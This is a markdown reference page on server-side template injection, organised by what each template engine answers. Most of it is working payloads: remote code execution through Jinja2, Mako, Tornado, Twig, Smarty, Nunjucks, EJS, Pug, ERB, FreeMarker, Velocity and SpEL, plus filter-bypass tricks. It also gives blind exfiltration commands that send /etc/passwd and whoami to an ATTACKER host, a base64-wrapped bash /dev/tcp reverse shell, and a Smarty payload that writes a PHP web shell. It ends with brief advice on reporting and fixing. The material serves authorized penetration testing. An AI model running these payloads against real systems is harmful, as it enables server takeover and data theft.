---
title: Server-side template injection — Reference
brand: SS<span>TI</span>
tagline: SSTI reference · by what the engine answers
sub: If your text becomes part of the template, the template engine works for you
---
A practical reference for finding and exploiting **server-side template injection**. It is
organised by what comes back when you type an expression: a number, an error, nothing. Use only
on systems you are authorized to test.

# Workflow

```
1. Find a field the site repeats back: here, on another page, in an email, in a PDF.
2. Type an expression in every syntax. Is anything evaluated?
3. Which engine? The arithmetic and the error messages tell.
4. Read what the template was given (variables, settings) before trying to run anything.
5. Run code: each engine has its own short road to a shell.
6. Refused? Filtered characters, no output, or a sandbox each have their own section.
```

# Is it evaluated? {#is-it-evaluated}

```
{{7*7}}    ${7*7}    <%= 7*7 %>    #{7*7}    {7*7}    {{7*'7'}}    @(7*7)    [[${7*7}]]
```

One line with everything, to see which piece changes:

```
a{{7*7}}b${7*7}c<%= 7*7 %>d#{7*7}e
```

If the page shows `49` somewhere, that syntax is live. If it shows your text unchanged, it is
data (or the output is escaped: look at the source). If it breaks, read the error.

Your text may already be **inside** an expression (`{{ "Hello " + NAME }}`,
`{% if NAME %}`). Then `{{7*7}}` is a syntax error but `7*7`, `"+7*7+"` or `}}{{7*7}}{{` work.

# Which engine

| You type | Answer | Engine |
|---|---|---|
| `{{7*'7'}}` | `7777777` | Jinja2 (Python) |
| `{{7*'7'}}` | `49` | Twig (PHP), Nunjucks (Node) |
| `{{7*7}}` works, `{{ cycler }}` fails, `{% import os %}` works | | Tornado (Python) |
| `${7*7}` | `49` | Mako (Python), FreeMarker (Java), Thymeleaf/SpEL, EL |
| `<%= 7*7 %>` | `49` | ERB (Ruby), EJS (Node), JSP |
| `#{7*7}` | `49` | Pug (Node), Ruby string interpolation, Thymeleaf |
| `{7*7}` | `49` | Smarty (PHP) |
| `{{7*7}}` unchanged, `{{this}}` prints `[object Object]` | | Handlebars (Node): no arithmetic |

| In the error | Engine |
|---|---|
| `jinja2.exceptions.UndefinedError`, `TemplateSyntaxError` | Jinja2 |
| `jinja2.exceptions.SecurityError` | Jinja2 in a sandbox |
| `mako.exceptions` | Mako |
| `<string>.generated.py`, `tornado.template.ParseError` | Tornado |
| `Twig\Error\SyntaxError` | Twig 2 and 3 (`Twig_Error_Syntax` in 1.x) |
| `Smarty\CompilerException`, `SmartyCompilerException` | Smarty |
| `(unknown path) [Line 1, Column 3]`, `Template render error` | Nunjucks |
| `Could not find matching close tag for "<%"` | EJS |
| `(erb):1: syntax error` | ERB |
| `freemarker.core.ParseException` | FreeMarker |
| `SpelEvaluationException`, `org.thymeleaf` | Spring: SpEL, Thymeleaf |

Break it on purpose: `{{`, `${`, `<%=`, `{{ a.b.c }}`, `{% zzz %}`.

# Python

## Jinja2 {#jinja2}

Read first: the context often has what you came for.

```
{{ config }}    {{ config.items() }}    {{ self.__dict__ }}    {{ request.environ }}    {{ settings }}
```

Then code. Any of these reaches `os`:

```
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ joiner.__init__.__globals__.os.popen('id').read() }}
{{ namespace.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
{{ ''.__class__.__mro__[1].__subclasses__() }}                 # the long way: find Popen in the list
```

In Flask there are more doors: `{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}`,
`{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}`,
`{{ url_for.__globals__.os.popen('id').read() }}`.

## Getting past filters in Jinja2 {#getting-past-filters-in-jinja2}

| Blocked | Use instead |
|---|---|
| `.` | `x\|attr('name')`, or `x['name']` |
| `[` `]` | `x\|attr('name')`, `x.get('key')`, `x.__getitem__(0)` |
| `_` | `'\x5f\x5fglobals\x5f\x5f'` inside a string, with `\|attr()` |
| a word (`os`, `popen`, `class`) | split it: `'o'~'s'`, `'\x6fs'`, `'po''pen'\|join`, `'SO'\|lower` |
| quotes | `request.args.x` (Flask), `dict(os=1)\|list\|first`, `chr` built from `()\|string` |
| `{{` | `{% print(...) %}`, `{% if ... %}1{% endif %}` |
| spaces | `{{lipsum|attr('x')}}` needs none |

```
{{ lipsum|attr('\x5f\x5fglobals\x5f\x5f')|attr('get')('\x6fs')|attr('p\x6fpen')('id')|attr('read')() }}
{{ lipsum|attr(request.args.a)|attr('get')(request.args.b)|attr(request.args.c)(request.args.d)|attr('read')() }}
```

The second one keeps every suspicious word in the query string (`?a=__globals__&b=os&c=popen&d=id`),
where the filter does not look. Flask only.

## Mako and Tornado {#mako-and-tornado}

```
Mako      ${7*7}    ${open('/etc/passwd').read()}
          <% import os %>${os.popen('id').read()}
          ${self.module.cache.util.os.popen('id').read()}

Tornado   {{7*7}}   {% import os %}{{ os.popen('id').read() }}
          {{ open('/etc/passwd').read() }}
          {{ __import__('os').popen('id').read() }}

Django    {{ settings.SECRET_KEY }}   {% debug %}   {% include 'admin/base.html' %}     data only
```

# PHP

## Twig {#twig}

```
{{ _self }}    {{ _context|keys|join(',') }}    {{ dump() }}             what is there (dump needs debug)
{{ ['id']|map('system')|join }}                                          Twig 1.41, 2.10, 3.x
{{ ['id']|filter('system') }}
{{ ['id',0]|sort('system')|join }}
{{ {'/etc/passwd':1}|keys|map('file_get_contents')|join }}               read a file without a shell
{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}     Twig 1.x only
```

Smarty: `{system('id')}` (old versions), `{$smarty.version}`,
`{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['c']); ?>",self::clearConfig())}`.
Blade and Latte: `{{ system('id') }}` and `{=system('id')}` if you can write a template at all.

# JavaScript and Ruby

## Node {#node}

```
Nunjucks    {{ range.constructor("return global.process.mainModule.require('child_process').execSync('id')")() }}
EJS         <%= global.process.mainModule.require('child_process').execSync('id') %>
Pug         #{global.process.mainModule.require('child_process').execSync('id')}
            - var x = global.process.mainModule.require('child_process').execSync('id')
Handlebars  no expressions: needs a helper that evaluates, or a known gadget chain for its version
```

Anything that gives you a function gives you `Function` through `.constructor`. If
`mainModule` is missing (ES modules), try `process.binding('spawn_sync')` or
`import('child_process')`.

## Ruby {#ruby}

```
ERB     <%= 7*7 %>    <%= File.read('/etc/passwd') %>    <%= `id` %>    <%= system('id') %>
        <%= IO.popen('id').read %>    <%= Dir.entries('/') %>
Slim    #{ `id` }
Liquid  data only: {{ site }}  {{ page }}  {% for x in site.users %}
```

# Java, briefly

```
FreeMarker   ${7*7}   <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
Velocity     #set($x=7*7)$x   #set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")
SpEL         ${7*7}   ${T(java.lang.Runtime).getRuntime().exec('id')}
Thymeleaf    __${T(java.lang.Runtime).getRuntime().exec('id')}__::.x     in a view name or fragment
```

# When it is harder

## No output {#no-output}

The template is rendered somewhere you cannot see: an email, a PDF, a background job.

```
1. Does it run?  Time:    {{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}
2. Out of band:           ... .popen('curl -s "http://ATTACKER/x?d=$(base64 -w0 /etc/passwd)"').read()
                          ... .popen('nslookup $(whoami).ATTACKER').read()
3. Somewhere you can read: write the output into the web root, a profile field, a log you can open.
4. One bit at a time:     ... .popen('grep -q ^root /etc/passwd && sleep 3').read()
```

Encode what you send (`base64 -w0`): keys and files have characters that break a URL.

## A sandbox {#a-sandbox}

`SecurityError`, `is not allowed`, `access to attribute ... is unsafe`: the engine itself refuses.
Stop hunting for the interpreter and look at what the template was **given**.

```
{{ self }}  {{ fmt }}  {{ helpers }}      print every variable the page mentions: a repr often lists methods
{{ user.__class__ }}                      which attributes are refused, and which are not
```

- Helpers written by the application are ordinary code with ordinary bugs: one that reads a
  file by name (`include`, `partial`, `asset`, `attachment`) takes `../`. If `../` is removed
  once, `....//` survives it. An absolute path may replace the base folder altogether.
- Objects from the application carry references: `order.customer.account`, a database handle,
  a settings object, a mailer.
- Known escapes exist for old versions (Jinja2 before 2.10.1 and `str.format`, Twig sandbox
  bypasses, FreeMarker `?api`). Check the version.

## From the template to a shell

```
bash -c 'bash -i >& /dev/tcp/ATTACKER/443 0>&1'
```

Quotes inside quotes inside a URL go wrong. Encode the command and decode it on the server:

```
echo 'bash -i >& /dev/tcp/ATTACKER/443 0>&1' | base64          # YmFzaCAtaSA+Ji...
{{ cycler.__init__.__globals__.os.popen('echo YmFzaCAtaSA+Ji... | base64 -d | bash').read() }}
```

# Reporting and fixing

- Show the smallest proof: `{{7*7}}` rendering 49, then one command (`id`), then stop.
- The fix is never a block list. Do not build templates from user input: pass the input as a
  **variable** to a fixed template (`render("Dear {{ name }}", name=input)`).
- If users must write templates, use a logic-less engine or a real sandbox, and review every
  helper and object handed to it as if it were an API exposed to the internet. It is.
